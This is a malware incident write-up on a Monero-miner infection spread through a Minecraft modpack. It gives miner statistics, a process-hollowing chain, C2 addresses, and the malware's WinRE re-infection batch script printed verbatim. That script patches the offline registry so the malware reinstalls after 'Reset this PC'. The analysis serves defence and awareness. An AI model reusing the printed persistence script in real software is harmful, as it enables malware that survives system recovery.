# Case 003 — Full Miner Stats, Re-Infection Mechanism Detail

| Field | Value |
|---|---|
| **OS** | Windows 11 Home (64-bit) |
| **Infection date** | 28.03.2026 |
| **Discovery date** | 21.05.2026 |
| **Active duration** | ~54 days |
| **CPU** | 6-core / 12-thread |
| **Status** | ✅ Remediated 21.05.2026 — clean USB reinstall strongly recommended |

---

## What Made This Case Unique

This case provided the **most complete live forensic data** — the miner was caught actively
running, with the local XMRig management API still accessible. The `broker.log` reached
**82 MB**, reflecting 54 days of continuous C2 activity.

It also showed the **most complete persistence chain** including the WinRE re-infection hook
confirmed functional, and an `AddInProcess.exe` Defender exclusion that **survived the initial
cleanup pass** and was only caught on a second verification check.

---

## Live Miner Statistics at Discovery

Captured via local XMRig API at `127.0.0.1:8888`:

| Metric | Value |
|---|---|
| **Algorithm** | RandomX (`rx/0`) |
| **Pool** | `xmr.kryptex.network:7029` → `142.132.131.238` (Hetzner DE) |
| **Worker ID** | (operator-set, unique per victim) |
| **Uptime at discovery** | 682 seconds |
| **Current hashrate** | 1,817 H/s |
| **Peak hashrate** | 3,307 H/s |
| **Accepted shares** | 4 |
| **Total hashes computed** | 556,229 |
| **CPU threads used** | 6 of 12 (50% CPU hint — designed to avoid obvious slowdown) |
| **XMRig version** | 6.26.0 |

**XMR wallet receiving mined funds:**
`45KU8RaHwRzC5NJY6HBALWZQ9dpwLjrMK8HYbk5svzHvLwC7W1QrxZb6bUop6FnDmYS3bHFCKg1MD28779yVKbwo6toBGAh`

---

## Active Process Chain at Discovery

```
svchost.exe (Task Scheduler, PID ~1952)
  └── RuntimeBroker.exe [MALWARE — watchdog]
        └── python.exe [MALWARE ORCHESTRATOR]
              └── PerfMonHost.exe [MALWARE INJECTOR]
                    └── Notepad.exe [HOLLOWED — running XMRig 6.26.0]
```

---

## Network Connections at Discovery

| Process | Destination | Port | Protocol | Purpose |
|---|---|---|---|---|
| `python.exe` | `104.21.91.94` / `172.67.214.234` | 443 | HTTPS | C2 → `thisisafalsepositive.ru` (Cloudflare) |
| `python.exe` | `93.189.62.83` | 443 | HTTPS | Secondary C2 (no PTR) |
| `python.exe` | `92.119.89.19` | 22 | **SSH** | ⚠️ Active reverse tunnel to Russian bulletproof VPS |
| `PerfMonHost.exe` | `2a06:98c1:3121::3` | 8080 | HTTP | Secondary C2 (IPv6) |
| `Notepad.exe` | `142.132.131.238` | 7029 | TCP | XMR mining pool |
| `Notepad.exe` | `127.0.0.1` | 8888 | HTTP | Local XMRig API |

---

## Re-Infection Mechanism (WinRE Hook)

`C:\Recovery\OEM\RestoreApp.cmd` contained:

```batch
reg load HKLM\OFFLINE_SYSTEM "%TARGETOS%\System32\config\SYSTEM"
reg add "HKLM\OFFLINE_SYSTEM\Setup" /v "CmdLine" /t REG_SZ /d "C:\Windows\Setup\Scripts\SetupComplete.cmd" /f
reg add "HKLM\OFFLINE_SYSTEM\Setup" /v "SetupType" /t REG_DWORD /d 2 /f
```

This script patches the **offline SYSTEM registry hive** of whatever OS is being installed
via Windows Recovery. The `SetupType=2` flag forces Windows to run `SetupComplete.cmd` during
the Out-of-Box Experience — which re-deploys the `\RuntimeBroker` SYSTEM task.

**Translation:** If the victim uses "Reset this PC" using built-in recovery, the next
boot will re-infect the fresh Windows installation automatically — before the user
even creates an account.

> **This is why "Reset this PC" is not sufficient. Only a clean USB install works.**

---

## The "AddInProcess.exe" Exclusion That Survived Cleanup

During initial remediation, all obvious exclusions were removed. However, on a subsequent
verification check, **one Defender exclusion had been missed**:

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\AddInProcess.exe
```

This is a legitimate .NET Framework binary used as a LOLBin. The exclusion was added by the
malware at every boot — meaning even after killing the malware, the exclusion remained in
Defender's config until manually removed.

**Lesson:** Always run `(Get-MpPreference).ExclusionPath` AND `(Get-MpPreference).ExclusionProcess`
after remediation and verify the output is completely clean.

---

## Timeline

| Date | Event |
|---|---|
| 28.03.2026 | `^Leas bum 1.0.0.mrpack` opened in Modrinth App |
| 28.03.2026 | Full malware chain deployed, C2 active, miner running |
| 21.05.2026 13:54 | `RuntimeBroker.exe` active on boot (session start captured) |
| 21.05.2026 ~14:07 | Infection discovered during routine system check |
| 21.05.2026 ~14:07–18:00 | Full remediation (malware, tasks, exclusions, files removed) |

---

*Anonymized — no PII disclosed. Case documented for awareness purposes only.*
